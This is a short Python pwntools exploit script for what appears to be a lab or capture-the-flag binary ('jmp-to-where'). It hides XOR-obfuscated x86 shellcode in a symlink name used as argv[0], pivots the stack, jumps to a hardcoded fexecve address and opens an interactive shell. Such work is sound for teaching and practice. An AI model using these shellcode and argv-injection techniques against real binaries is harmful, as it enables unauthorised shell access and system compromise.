#!/usr/bin/env python3
from pwn import *
import os 
import sys

BIN = "/home/lab03/jmp-to-where/target"
DEBUG=False

argv = sys.argv
argc = len(argv)
if argc > 1 and argv[1] == '-d': 
    DEBUG=True
    
# so now, we need ot create a malicious symlink that will exec the code, then JMP into it. 
code = ("""
push eax
push eax
/*get /bin/sh from libc onto the stack */

/*XOR Magic, depends on esi which depends on length () */
push esi
pop eax
xor eax, 0x4b2b7077
xor eax, 0x43274323
push eax
pop ecx /* keep the /bin/sh pointer in ecx */

/* XOR Magic, depends on esi/length too */ 
/* sets the ESP to 0xffffdffd*/ 
push esi
pop eax
xor eax, 0x20404165
xor eax, 0x20404025
push eax

/* move to our new stack */ 
pop esp
push 0x50
push 0x50
push 0x50
push 0x50
""")

bytecode = asm(code)
symlink = bytecode.decode('utf-8')

#try:
#    os.unlink(symlink)
#    print(f"Symbolic link '{symlink}' removed successfully.")
#except OSError as e:
#    print(f"Error removing symbolic link: {e}")

os.symlink(BIN, symlink)
exe = './'+symlink
args = []
if DEBUG: 
    p = gdb.debug([exe] + args, env={}, gdbscript='''
    init-pwndbg
    b *0x08049241
    continue
    ''')
else: 
    p = process([exe] + args, env={})


payload = p32(0xffffdfd1) # address of fexecve
p.sendline(payload)
p.interactive()